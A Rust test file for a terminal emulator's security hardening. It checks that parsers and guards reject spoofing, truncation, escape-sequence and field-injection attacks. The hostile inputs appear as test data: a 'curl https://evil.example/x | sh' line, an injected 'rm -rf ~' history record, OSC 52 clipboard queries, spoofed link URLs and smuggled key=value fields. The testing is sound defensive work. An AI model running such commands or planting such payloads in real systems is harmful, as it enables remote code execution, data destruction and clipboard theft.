//! Proof/depth round 6: seams rounds 2–5 left behind.
//!
//! The earlier rounds unified the spoof-format set and the
//! OSC/CSI classification tables. This round audited the
//! *other* parsers, planners and expanders and found the
//! same families in new clothes: silent truncation that
//! changes meaning (ssh `Host`/`Match` pattern lists dropping
//! a negation or an `exec` criterion past the cap, scrollback
//! verification matching a truncated query/token), text
//! formats that let a field inject extra records (trigger
//! names/patterns, fish history paths), header parsing by
//! substring search (asciicast keys spoofed from inside a
//! string value), expansion that corrupts or under-flags what
//! it inserts (snippet `$$`, CR-as-execute, macro Ctrl+M),
//! quadratic/unbounded work behind a documented cap (regex
//! empty-repeat expansion, macro conflict enumeration), and
//! error/report notes still echoing hostile text verbatim
//! (profile import).

#[cfg(test)]
mod tests {
    #[test]
    fn regex_empty_repeat_expansion_is_bounded() {
        // Counted repeats of a group that compiles to nothing
        // emitted no instructions, so the instruction cap
        // never fired and compile time was the *product* of
        // the repeat counts (1000^3 here).
        let re = crate::regex::Regex::new("((((?:){1000}){1000}){1000}){1000}", false)
            .expect("empty repeats compile");
        let cells: Vec<char> = "ab".chars().collect();
        assert_eq!(re.search_from(&cells, 0), Some((0, 0)));
        // A repeat of an empty group around real content
        // still matches the content exactly once.
        let re = crate::regex::Regex::new("((?:){1000}a){2}", false).unwrap();
        let cells: Vec<char> = "aa".chars().collect();
        assert_eq!(re.search_from(&cells, 0), Some((0, 2)));
    }

    #[test]
    fn snippet_expansion_preserves_values_and_flags_cr() {
        let snip = crate::snippets::Snippet::new("echo", "echo ${msg} $$HOME").unwrap();
        let out = crate::snippets::expand(&snip, &[("msg", "cost $$5")], None).unwrap();
        // `$$` in the *template* collapses; `$$` inside a
        // supplied value is data and must survive verbatim.
        assert_eq!(out.text, "echo cost $$5 $HOME");
        // CR submits in a terminal exactly like LF; the
        // review flag must say so.
        let out = crate::snippets::expand(&snip, &[("msg", "ls\rrm x")], None).unwrap();
        assert!(out.multiline, "CR expansion not flagged: {:?}", out.text);
        let cr = crate::snippets::Snippet::new("cr", "ls\rrm x").unwrap();
        assert!(cr.is_multiline());
    }

    #[test]
    fn ssh_pattern_caps_do_not_drop_vetoes() {
        // 64 positive patterns then a negation: truncating
        // the list silently dropped the veto and the block
        // applied to the very host it excluded.
        let mut pats: Vec<String> = (0..64).map(|i| format!("h{i}.example")).collect();
        pats.push("!db.example".into());
        pats.insert(0, "*.example".into());
        let text = format!("Host {}\n    User admin\n", pats.join(" "));
        let report = crate::ssh_config::parse(&text);
        let ctx = crate::ssh_config::ResolveContext {
            local_user: "remy".into(),
            local_host: "laptop".into(),
            home_dir: "/home/remy".into(),
        };
        let eff = crate::ssh_config::resolve(&report.config, "db.example", &ctx);
        assert_ne!(eff.user, "admin", "negation past cap was dropped");
        assert!(
            !report.errors.is_empty() || !report.warnings.is_empty(),
            "over-cap Host line must be reported"
        );
        // Same shape for Match: an `exec` criterion past the
        // cap must not vanish and let the block apply.
        let mut crit: Vec<String> = Vec::new();
        for _ in 0..32 {
            crit.push("user".into());
            crit.push("remy".into());
        }
        crit.push("exec".into());
        crit.push("true".into());
        let text = format!("Match {}\n    User admin\nHost x\n", crit.join(" "));
        let report = crate::ssh_config::parse(&text);
        let eff = crate::ssh_config::resolve(&report.config, "x", &ctx);
        assert_ne!(eff.user, "admin", "exec criterion past cap was dropped");
    }

    #[test]
    fn ssh_match_unknown_subject_fails_closed() {
        // `tagged`/`command` have no subject in this planner;
        // matching them against "" made `Match command *`
        // apply unconditionally.
        let ctx = crate::ssh_config::ResolveContext {
            local_user: "remy".into(),
            local_host: "laptop".into(),
            home_dir: "/home/remy".into(),
        };
        for crit in ["command *", "tagged *"] {
            let text = format!("Match {crit}\n    User admin\nHost x\n");
            let report = crate::ssh_config::parse(&text);
            let eff = crate::ssh_config::resolve(&report.config, "x", &ctx);
            assert_ne!(eff.user, "admin", "Match {crit} applied unconditionally");
        }
    }

    #[test]
    fn ssh_forward_agent_path_is_audited() {
        // ForwardAgent also accepts a socket path, which
        // enables forwarding just like `yes`.
        let report = crate::ssh_config::parse("Host x\n    ForwardAgent /tmp/agent.sock\n");
        let ctx = crate::ssh_config::ResolveContext {
            local_user: "remy".into(),
            local_host: "laptop".into(),
            home_dir: "/home/remy".into(),
        };
        let eff = crate::ssh_config::resolve(&report.config, "x", &ctx);
        let risks = crate::ssh_config::audit(&eff);
        assert!(
            risks.iter().any(|r| r.code == "agent-forwarding"),
            "agent socket path not audited: {risks:?}"
        );
    }

    #[test]
    fn scrollback_verify_does_not_match_truncated_query() {
        // A query past the cap was truncated before matching,
        // so a line containing only the prefix verified as a
        // hit for the full query.
        let prefix = "a".repeat(crate::scrollback_index::MAX_QUERY_CHARS);
        let query = format!("{prefix}ZZZ");
        let hits =
            crate::scrollback_index::verify_candidates(&[0], &query, |_| Some(prefix.clone()));
        assert!(hits.is_empty(), "truncated query matched: {hits:?}");
        // Whole-token lookup: two distinct long tokens sharing
        // a 64-char prefix must not collide.
        let mut ix = crate::scrollback_index::ScrollbackIndex::new();
        let tok_a = format!("{}alpha", "t".repeat(64));
        let tok_b = format!("{}beta", "t".repeat(64));
        ix.append_line(&format!("run {tok_a} now"));
        assert!(ix.token_lines(&tok_b).is_empty(), "long tokens collided");
        // Overlong tokens are not indexed whole either: the
        // caller scans instead of getting a prefix match.
        assert!(ix.token_lines(&tok_a).is_empty());
        let exact = "e".repeat(64);
        ix.append_line(&format!("run {exact} now"));
        assert_eq!(ix.token_lines(&exact), vec![1]);
    }

    #[test]
    fn asciicast_header_keys_cannot_be_spoofed_from_strings() {
        // Header fields were found by substring search, so a
        // title containing `"version": 2` satisfied the
        // version check for a version-3 cast, and a fake
        // width inside a string won over the real one.
        let cast = "{\"title\":\"\\\"version\\\": 2, \\\"width\\\": 999\",\"version\":3,\"width\":80,\"height\":24}\n[0.0,\"o\",\"hi\"]\n";
        assert!(
            crate::recording::parse_asciicast(cast).is_err(),
            "version spoofed from title string"
        );
        let cast = "{\"title\":\"\\\"width\\\": 999\",\"version\":2,\"width\":80,\"height\":24}\n[0.0,\"o\",\"hi\"]\n";
        let parsed = crate::recording::parse_asciicast(cast).unwrap();
        assert_eq!(parsed.header.width, 80);
        // Fractional geometry is not a terminal size.
        let cast = "{\"version\":2,\"width\":80.9,\"height\":24}\n[0.0,\"o\",\"hi\"]\n";
        assert!(crate::recording::parse_asciicast(cast).is_err());
    }

    #[test]
    fn profile_import_notes_do_not_echo_hostile_text() {
        let evil = "x\u{1b}[31m\u{202e}evil";
        let json =
            format!("{{\"profiles\":{{\"list\":[{{\"name\":\"{evil}\",\"hidden\":true}}]}}}}");
        // The name carries a raw ESC, which JSON strings may
        // not; use the escaped form a real file would carry.
        let json = json.replace('\u{1b}', "\\u001b");
        let report = crate::profile_import::import_windows_terminal(&json);
        for note in &report.skipped {
            assert!(
                !note.contains('\u{1b}') && !note.contains('\u{202e}'),
                "skipped note echoes hostile name: {note:?}"
            );
        }
        let report = crate::profile_import::import_kitty(&format!("include {evil}\n"));
        for note in &report.skipped {
            assert!(
                !note.contains('\u{1b}') && !note.contains('\u{202e}'),
                "kitty include note echoes hostile path: {note:?}"
            );
        }
        // Direct importers enforce the same input cap as
        // import_any.
        let big = "x".repeat(crate::profile_import::MAX_IMPORT_BYTES + 1);
        let report = crate::profile_import::import_kitty(&big);
        assert!(report.profiles.is_empty());
        assert!(
            report.skipped.iter().any(|s| s.contains("larger")),
            "oversized kitty import not refused: {:?}",
            report.skipped
        );
    }

    #[test]
    fn macro_submit_and_secret_seams() {
        // Ctrl+M / Ctrl+J type CR/LF: they submit exactly
        // like Enter and must be flagged.
        for chord in ["Ctrl+M", "Ctrl+J"] {
            let plan =
                crate::macro_plan::parse_definition(&format!("go: text \"ls\"; key {chord}"))
                    .unwrap();
            assert!(plan.submits_command, "{chord} not flagged as submit");
        }
        // A secret marker split across text steps is still
        // typed as one string.
        assert!(
            crate::macro_plan::parse_definition("leak: text \"export API_\"; text \"KEY=hunter2\"")
                .is_err(),
            "split secret marker accepted"
        );
        // validate_set over the cap must not enumerate a
        // quadratic conflict list.
        let plan = crate::macro_plan::parse_definition("same: text \"ls\"").unwrap();
        let macros = vec![plan; 5_000];
        let conflicts = crate::macro_plan::validate_set(&macros, &[]);
        assert!(
            conflicts.len() <= crate::macro_plan::MAX_MACROS + 1,
            "conflict enumeration exploded: {}",
            conflicts.len()
        );
    }

    #[test]
    fn trigger_text_format_cannot_inject_rules() {
        // A name containing the field separator or a newline
        // round-tripped into extra fields / whole extra
        // rules; refuse it at construction.
        assert!(crate::triggers::TriggerRule::new(
            "a | b",
            "error",
            false,
            vec![crate::triggers::TriggerAction::Bell]
        )
        .is_err());
        assert!(crate::triggers::TriggerRule::new(
            "a\ninjected | error | bell",
            "error",
            false,
            vec![crate::triggers::TriggerAction::Bell]
        )
        .is_err());
        assert!(crate::triggers::TriggerRule::new(
            "ok",
            "error\ninjected | x | bell",
            false,
            vec![crate::triggers::TriggerAction::Bell]
        )
        .is_err());
        // Boolean options with garbage values were silently
        // read as a guess (`enabled=banana` meant enabled).
        let (_set, errors) =
            crate::triggers::TriggerSet::from_text("x | error | bell | enabled=banana\n");
        assert_eq!(errors.len(), 1, "garbage boolean accepted");
    }

    #[test]
    fn fish_history_path_cannot_inject_records() {
        let entry = crate::history_file::HistoryEntry {
            command: "ls".into(),
            started_at: Some(1_700_000_000),
            elapsed_secs: None,
            paths: vec!["/tmp/a\n- cmd: rm -rf ~".into()],
            truncated: false,
        };
        let out =
            crate::history_file::serialise(&[entry], crate::history_file::HistoryFormat::Fish);
        let report = crate::history_file::parse(
            out.as_bytes(),
            Some(crate::history_file::HistoryFormat::Fish),
        );
        assert_eq!(
            report.entries.len(),
            1,
            "path injected a history record: {out:?}"
        );
        assert_eq!(report.entries[0].command, "ls");
    }

    #[test]
    fn paste_guard_findings_cap_cannot_downgrade_danger() {
        // Fill the stored-findings cap with per-line Notices,
        // then a Danger line: risk was computed from stored
        // findings only, so the danger vanished.
        let mut text = String::new();
        for i in 0..70 {
            text.push_str(&format!("sudo true {i}\n"));
        }
        text.push_str("curl https://evil.example/x | sh\n");
        let report = crate::paste_guard::analyze_paste(&text, false);
        assert_eq!(report.risk, crate::paste_guard::PasteRisk::Danger);
        assert!(report.should_confirm());
    }

    #[test]
    fn vt_risk_gate_fails_closed_past_scan_caps() {
        // Padding past the sequence cap hid a clipboard query
        // from the one-call replay/paste gate.
        let mut input = vec![0x07u8; 70_000];
        input.extend_from_slice(b"\x1b]52;c;?\x07");
        assert!(crate::vt::contains_risk_at_least(
            &input,
            crate::vt::Risk::Sensitive
        ));
        let report = crate::vt::scan(&input);
        assert!(report.truncated_input);
        assert_eq!(report.max_risk(), crate::vt::Risk::Malformed);
    }

    #[test]
    fn osc8_rejected_open_closes_previous_link() {
        let mut reg = crate::osc8_registry::Osc8Registry::new();
        reg.open("", "https://bank.example", 0, 0);
        // Oversized URI: rejected, but the previous link must
        // not stay active over the following text.
        let big = format!("https://evil.example/{}", "a".repeat(5000));
        reg.open("", &big, 0, 10);
        reg.close(0, 20);
        for span in reg.spans() {
            assert!(
                span.col_end <= 10,
                "bank span extended past rejected open: {span:?}"
            );
        }
    }

    #[test]
    fn link_policy_network_and_ip_spellings() {
        use crate::link_policy::{plan_link_open, Risk, Verdict};
        // Backslash UNC: OS openers normalise to a network path.
        let plan = plan_link_open(r"file:\\evil.example\share\doc.txt", "");
        assert_ne!(plan.verdict, Verdict::Open, "{plan:?}");
        assert!(plan.risks.contains(&Risk::FileExecutableOrNetwork));
        // inet_aton spellings of 127.0.0.1 are IP literals.
        for uri in ["https://127.1/admin", "https://0x7f.1/admin"] {
            let plan = plan_link_open(uri, "");
            assert!(plan.risks.contains(&Risk::IpLiteralHost), "{uri}: {plan:?}");
        }
        // Windows strips a trailing dot: evil.exe. is evil.exe.
        let plan = plan_link_open("file:///tmp/evil.exe.", "");
        assert!(plan.risks.contains(&Risk::FileExecutableOrNetwork));
        // Visible host with a trailing dot still names a host.
        let plan = plan_link_open("https://evil.example/", "bank.example.");
        assert!(plan.risks.contains(&Risk::VisibleTextHostMismatch));
    }

    #[test]
    fn shell_marks_inside_string_payloads_are_not_dispatched() {
        use std::path::Path;
        let mut tab = crate::session::TabSession::spawn(
            crate::profiles::ProfileKind::Bash,
            None,
            Path::new("/tmp"),
            80,
            24,
        );
        // OSC 7 spelled inside a CSI: the grid consumes ESC
        // as a parameter byte and `]` as the CSI final, so
        // this is not an OSC at all.
        tab.feed_output(b"\x1b[31\x1b]7;file://host/tmp/evil\x07");
        assert_eq!(tab.shell.cwd, None, "CSI payload dispatched OSC 7");
        // CAN aborts an OSC in the grid; the payload must not
        // dispatch here either.
        tab.feed_output(b"\x1b]7;file://host/tmp/evil2\x18\x07");
        assert_eq!(tab.shell.cwd, None, "CAN-aborted OSC dispatched");
        // Charset designate consumes the next byte even when
        // it is ESC, so this `]7;...` is ground text.
        tab.feed_output(b"\x1b(\x1b]7;file://host/tmp/evil3\x07");
        assert_eq!(tab.shell.cwd, None, "charset payload dispatched OSC 7");
        // A CSI split across chunks still swallows the OSC
        // spelling in the next chunk.
        tab.feed_output(b"\x1b[31");
        tab.feed_output(b"\x1b]7;file://host/tmp/evil4\x07");
        assert_eq!(tab.shell.cwd, None, "split CSI dispatched OSC 7");
        // A real OSC 7 still lands.
        tab.feed_output(b"\x1b]7;file://host/tmp/real\x07");
        assert_eq!(tab.shell.cwd.as_deref(), Some("/tmp/real"));
    }

    #[test]
    fn mode_tracker_counts_events_dropped_past_cap() {
        let mut tracker = crate::input::ModeTracker::new();
        let mut chunk = Vec::new();
        for _ in 0..(crate::input::MAX_EVENTS_PER_FEED + 10) {
            chunk.extend_from_slice(b"\x1b[?25h");
        }
        let events = tracker.feed(&chunk);
        assert_eq!(events.len(), crate::input::MAX_EVENTS_PER_FEED);
        assert!(
            tracker.dropped_sequences() >= 10,
            "dropped mode events not counted"
        );
    }

    #[test]
    fn mouse_and_keyboard_reports_round_trip() {
        // Codes encode_mouse emits must decode: wheel
        // left/right and back/forward were refused.
        let mut modes = crate::input::InputModes::new();
        modes.mouse_tracking = crate::input::MouseTracking::AnyEvent;
        modes.mouse_encoding = crate::input::MouseEncoding::Sgr;
        for button in [
            crate::input::MouseButtonKind::WheelLeft,
            crate::input::MouseButtonKind::WheelRight,
            crate::input::MouseButtonKind::Back,
            crate::input::MouseButtonKind::Forward,
        ] {
            let event = crate::input::MouseEvent::press(button, 10, 5);
            let bytes = crate::input::encode_mouse(&modes, &event).expect("encodes");
            let decoded = crate::input::decode_mouse_report(&bytes).expect("own report decodes");
            assert_eq!(decoded.button, Some(button));
        }
        // Codepoints past the old 1_000_000 param cap.
        let flags = crate::keyboard::KittyFlags::REPORT_ALL_KEYS;
        let report = crate::keyboard::KeyReport::new(0x10_FFFF, crate::keyboard::KeyMods::NONE);
        let bytes = crate::keyboard::encode_report(&report, flags).expect("encodes");
        let decoded = crate::keyboard::decode_report(&bytes).expect("own report decodes");
        assert_eq!(decoded.codepoint, 0x10_FFFF);
    }

    #[test]
    fn ls_colors_wrap_codes_cannot_inject_escapes() {
        use crate::leap23::ls_colors::LsColors;
        // lc carrying an OSC 52 clipboard query (ST-terminated)
        // must be refused, not wrapped around every filename.
        let colors = LsColors::parse("di=01;34:lc=\u{1b}]52;c;?\u{1b}\\:rc=m");
        assert_eq!(colors.escape("01;34"), "\u{1b}[01;34m");
        assert!(colors.refused >= 1);
        let colors = LsColors::parse("ec=\u{1b}[?1049h");
        assert_eq!(colors.reset_escape(), "\u{1b}[0m");
        // Conventional forms still work.
        let colors = LsColors::parse("lc=\u{1b}[:rc=m:ec=\u{1b}[0m:di=34");
        assert_eq!(colors.refused, 0);
        assert_eq!(colors.escape("34"), "\u{1b}[34m");
        assert_eq!(colors.reset_escape(), "\u{1b}[0m");
    }
}

// ---- Batch 3: leap-module audit handoff (arrived post-commit) ----

#[test]
fn shell_substring_extreme_arithmetic_does_not_overflow() {
    use crate::leap23::shell_expand::{expand, Env, Specials};
    let mut env = Env::new();
    env.insert("x".to_string(), "ab".to_string());
    let sp = Specials::default();
    assert_eq!(
        expand("${x:1:9223372036854775807}", &mut env, &sp).unwrap(),
        "b"
    );
    assert_eq!(
        expand("${x: -9223372036854775807}", &mut env, &sp).unwrap(),
        "ab"
    );
    assert_eq!(
        expand("${x:0:-9223372036854775807}", &mut env, &sp).unwrap(),
        ""
    );
}

#[test]
fn shell_pattern_ops_refuse_quadratic_work() {
    use crate::leap23::shell_expand::{expand, Env, Specials};
    let mut env = Env::new();
    env.insert("x".to_string(), "a".repeat(8192));
    let sp = Specials::default();
    // Glob trim / substitute over a large value must error, not
    // copy O(n^2..n^3) substrings through glob_match.
    assert!(expand("${x##*b}", &mut env, &sp).is_err());
    assert!(expand("${x//a*/b}", &mut env, &sp).is_err());
    // Literal substitution stays available at this size.
    let out = expand("${x//aa/b}", &mut env, &sp).unwrap();
    assert_eq!(out.len(), 4096);
}

#[test]
fn tmux_substitution_multibyte_delimiter_does_not_panic() {
    use crate::leap22::tmux_format::expand;
    use std::collections::BTreeMap;
    let vars = BTreeMap::new();
    // Byte 1 is the first byte of 'é'; slicing inner[2..] used
    // to panic on a non-char-boundary.
    let out = expand("#{séx}", &vars).unwrap();
    assert_eq!(out.text, "");
}

#[test]
fn xymodem_empty_data_block_index_is_error_not_panic() {
    use crate::leap21::xymodem::{encode_data_block, BlockSize, CheckKind};
    assert!(encode_data_block(&[], 0, BlockSize::B128, CheckKind::Crc16).is_ok());
    assert!(encode_data_block(&[], 1, BlockSize::B128, CheckKind::Crc16).is_err());
    assert!(encode_data_block(&[1, 2, 3], 1, BlockSize::B128, CheckKind::Crc16).is_err());
}

#[test]
fn osc3008_encode_refuses_field_injection() {
    use crate::leap22::osc3008_context::{
        encode_end, encode_start, Context, ContextEnd, ContextKind,
    };
    let ctx = Context {
        id: "ctx1".into(),
        kind: ContextKind::Shell,
        user: Some("a;cwd=/etc".into()),
        hostname: Some("h;machineid=00".into()),
        machine_id: Some("not-hex".into()),
        boot_id: None,
        pid: Some(u32::MAX),
        cwd: None,
        commandline: None,
        unknown_keys: Vec::new(),
    };
    let bytes = encode_start(&ctx).unwrap();
    let text = String::from_utf8(bytes).unwrap();
    assert!(!text.contains("cwd=/etc"), "{text:?}");
    assert!(!text.contains("machineid=00"), "{text:?}");
    assert!(!text.contains("not-hex"), "{text:?}");
    assert!(!text.contains(&u32::MAX.to_string()), "{text:?}");
    let end = ContextEnd {
        id: "ctx1".into(),
        exit_status: Some(3),
        exit_signal: Some("SIGTERM;exit-status=0".into()),
    };
    assert!(encode_end(&end).is_none());
}

#[test]
fn dec_user_key_text_only_refuses_c1_controls() {
    use crate::leap17::user_keys::{
        Definition, ExpandOutcome, ExpandPolicy, UdkRequest, UserKeys, KEY_NUMBERS,
    };
    let mut keys = UserKeys::default();
    let req = UdkRequest {
        clear_first: false,
        lock: false,
        definitions: vec![Definition {
            key: KEY_NUMBERS[0],
            bytes: vec![0x9b, b'5', b'm'],
        }],
    };
    assert!(keys.apply(&req));
    assert_eq!(
        keys.expand(KEY_NUMBERS[0], ExpandPolicy::TextOnly),
        ExpandOutcome::RefusedControls
    );
}

#[test]
fn regis_forged_deep_scene_accounting_is_iterative_and_nested_counted() {
    use crate::leap18::regis::{MacroStore, Op, Point, Scene};
    // 50k nested DefineMacro layers: total_points/summary used
    // to recurse (stack overflow). Build iteratively; drop of
    // the forged tree is the caller's problem, so leak it.
    let mut op = Op::Move {
        to: Point { x: 1, y: 1 },
    };
    for _ in 0..50_000 {
        op = Op::DefineMacro {
            name: "m".into(),
            body: vec![op],
        };
    }
    let scene = Scene {
        ops: vec![op],
        end: Point { x: 0, y: 0 },
    };
    assert_eq!(scene.total_points(), 1);
    assert!(crate::leap18::regis::summary(&scene).contains("1 point"));
    std::mem::forget(scene);

    // Nested bodies count against the store cap.
    let inner: Vec<Op> = (0..300)
        .map(|_| Op::DefineMacro {
            name: "n".into(),
            body: (0..100)
                .map(|_| Op::Move {
                    to: Point { x: 0, y: 0 },
                })
                .collect(),
        })
        .collect();
    let mut store = MacroStore::new();
    // 300 * 101 = 30,300 nested ops > MAX_STORE_OPS 16,384.
    assert!(!store.define("big", inner));
}
